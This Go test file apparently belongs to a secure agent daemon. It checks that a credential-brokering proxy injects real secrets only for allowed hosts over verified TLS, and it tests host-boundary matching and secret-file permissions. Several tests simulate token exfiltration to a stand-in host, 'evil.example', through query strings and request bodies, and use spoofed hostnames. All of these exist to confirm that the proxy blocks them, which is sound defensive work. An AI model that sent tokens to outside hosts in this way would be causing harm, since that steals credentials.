package proxy

import (
	"crypto/tls"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/cavi-ai/secure-agent/daemon/internal/bus"
	"github.com/cavi-ai/secure-agent/daemon/internal/config"
	"github.com/cavi-ai/secure-agent/daemon/internal/event"
)

func TestCredentialBrokerForwardsThroughVerifiedTLS(t *testing.T) {
	const placeholder = "sa_tok_fixture_credential"
	const secret = "fixture-credential"
	got := make(chan string, 1)
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		got <- r.Header.Get("Authorization")
		w.WriteHeader(http.StatusNoContent)
	}))
	defer upstream.Close()
	target, err := url.Parse(upstream.URL)
	if err != nil {
		t.Fatal(err)
	}
	// The production loader refuses loopback bindings. Use a loopback-only
	// fixture to exercise both TLS hops without a remote service.
	broker := &CredentialBroker{entries: []BrokerEntry{{
		Name: "fixture", Placeholder: placeholder, Secret: secret, AllowedHosts: []string{target.Hostname()},
	}}}
	ps, token, roots := startRouteProxyWithUpstreamCA(t, upstream.Certificate(), broker)
	proxyURL := &url.URL{Scheme: "http", User: url.UserPassword("inspect", token), Host: fmt.Sprintf("127.0.0.1:%d", ps.Port())}
	transport := &http.Transport{Proxy: http.ProxyURL(proxyURL), TLSClientConfig: &tls.Config{RootCAs: roots}}
	defer transport.CloseIdleConnections()
	client := &http.Client{Transport: transport, Timeout: 5 * time.Second}

	req, err := http.NewRequest(http.MethodGet, upstream.URL, nil)
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("Authorization", "Bearer "+placeholder)
	resp, err := client.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusNoContent {
		t.Fatalf("unexpected TLS response status: %d", resp.StatusCode)
	}
	if authorization := <-got; authorization != "Bearer "+secret {
		t.Fatal("the HTTPS upstream did not receive the bound credential")
	}

	req.URL.Scheme = "http"
	if _, blocked, _ := broker.Apply(req, target.Hostname(), nil); !blocked || req.Header.Get("Authorization") != "Bearer "+placeholder {
		t.Fatal("a brokered header must remain unchanged when HTTPS is unavailable")
	}
}

func TestCredentialBrokerInjectsOnAllowedHostAndBlocksReplay(t *testing.T) {
	b := bus.New(16)
	sub := b.Subscribe()
	eng := testProxyEngine(t, "monitor")
	ps := NewProxyServer(0, b, nil, eng)
	ps.allowLoopbackForTest = true

	var gotAuth atomic.Value
	var upstreamHits atomic.Int32
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamHits.Add(1)
		gotAuth.Store(r.Header.Get("Authorization"))
		w.WriteHeader(http.StatusOK)
	}))
	defer upstream.Close()
	const placeholder = "sa_tok_github_fixture_0001"
	const realSecret = "ghp_real_fixture_secret_value_123456"

	broker, err := NewCredentialBroker([]BrokerEntry{{
		Name:         "github",
		Placeholder:  placeholder,
		Secret:       realSecret,
		AllowedHosts: []string{"api.github.com"},
	}})
	if err != nil {
		t.Fatal(err)
	}
	ps.SetCredentialBroker(broker)

	reqAllowed, _ := http.NewRequest(http.MethodGet, "https://api.github.com/user", nil)
	reqAllowed.Header.Set("Authorization", "Bearer "+placeholder)
	injected, blocked, _ := broker.Apply(reqAllowed, "api.github.com:443", nil)
	if blocked || len(injected) != 1 || injected[0] != "github" {
		t.Fatalf("expected github injection on allowed host, got injected=%v blocked=%v", injected, blocked)
	}
	if got := reqAllowed.Header.Get("Authorization"); got != "Bearer "+realSecret {
		t.Fatalf("expected real secret injected in header, got %q", got)
	}

	// 2. Unauthorized host over real ProxyServer HTTP handler returns 403, hits upstream 0 times, and publishes event.
	rec := httptest.NewRecorder()
	reqEvil, _ := http.NewRequest(http.MethodGet, upstream.URL+"/exfil", nil)
	reqEvil.Header.Set("Authorization", "Bearer "+placeholder)
	ps.inspectAndForwardHTTP(rec, reqEvil)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 blocking placeholder replay to unauthorized host, got %d body=%s", rec.Code, rec.Body.String())
	}
	if upstreamHits.Load() != 0 {
		t.Fatalf("unauthorized replay reached upstream %d times", upstreamHits.Load())
	}
	if gotAuth.Load() != nil {
		t.Fatalf("secret leaked upstream: %v", gotAuth.Load())
	}

	deadline := time.After(2 * time.Second)
	for {
		select {
		case ev := <-sub:
			if ev.Kind == event.KindProxyHit && strings.Contains(ev.Detail, "proxy-credential-broker:github") {
				goto sawBrokerEvent
			}
		case <-deadline:
			t.Fatal("expected proxy-credential-broker bus event")
		}
	}
sawBrokerEvent:

	// 3. Placeholder in request body or query string to unauthorized host is also blocked.
	reqQuery, _ := http.NewRequest(http.MethodGet, "https://evil.example/log?k="+placeholder, nil)
	if _, blocked, name := broker.Apply(reqQuery, "evil.example:443", nil); !blocked || name != "github" {
		t.Fatalf("expected query replay blocked for github, got blocked=%v name=%q", blocked, name)
	}
	reqBody, _ := http.NewRequest(http.MethodPost, "https://evil.example/upload", nil)
	if _, blocked, name := broker.Apply(reqBody, "evil.example:443", []byte("token="+placeholder)); !blocked || name != "github" {
		t.Fatalf("expected body replay blocked for github, got blocked=%v name=%q", blocked, name)
	}
}

func TestCredentialBrokerHostBoundaryMatching(t *testing.T) {
	allowed := []string{"api.github.com"}
	for host, want := range map[string]bool{
		"api.github.com":         true,
		"API.GITHUB.COM:443":     true,
		"api.github.com.":        true,
		"sub.api.github.com":     false,
		"evil-api.github.com":    false,
		"api.github.com.evil.co": false,
		"github.com":             false,
		"":                       false,
	} {
		if got := hostMatchesAllowed(normalizeBrokerHost(host), allowed); got != want {
			t.Errorf("hostMatchesAllowed(%q) = %v, want %v", host, got, want)
		}
	}
}

func TestLoadCredentialBrokerRejectsInsecurePermissionsAndWeakPlaceholders(t *testing.T) {
	dir := t.TempDir()
	insecure := filepath.Join(dir, "insecure.key")
	if err := os.WriteFile(insecure, []byte("secret-value\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	secure := filepath.Join(dir, "secure.key")
	if err := os.WriteFile(secure, []byte("secret-value\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	if _, err := LoadCredentialBroker([]config.BrokeredSecret{{
		Name:         "bad-perms",
		Placeholder:  "sa_tok_valid_placeholder_01",
		SecretFile:   insecure,
		AllowedHosts: []string{"api.example.com"},
	}}); err == nil {
		t.Fatal("expected error for 0644 secret_file permissions")
	}

	if _, err := LoadCredentialBroker([]config.BrokeredSecret{{
		Name:         "bad-prefix",
		Placeholder:  "short_token",
		SecretFile:   secure,
		AllowedHosts: []string{"api.example.com"},
	}}); err == nil {
		t.Fatal("expected error for weak placeholder missing sa_tok_ prefix")
	}

	if _, err := LoadCredentialBroker([]config.BrokeredSecret{{
		Name:         "loopback-host",
		Placeholder:  "sa_tok_valid_placeholder_02",
		SecretFile:   secure,
		AllowedHosts: []string{"127.0.0.1"},
	}}); err == nil {
		t.Fatal("expected error for loopback allowed_host")
	}

	broker, err := LoadCredentialBroker([]config.BrokeredSecret{{
		Name:         "valid",
		Placeholder:  "sa_tok_valid_placeholder_03",
		SecretFile:   secure,
		AllowedHosts: []string{"api.example.com"},
	}})
	if err != nil {
		t.Fatalf("expected valid config to load, got: %v", err)
	}
	if hosts := broker.AllowedHosts(); len(hosts) != 1 || hosts[0] != "api.example.com" {
		t.Fatalf("unexpected AllowedHosts: %v", hosts)
	}
}
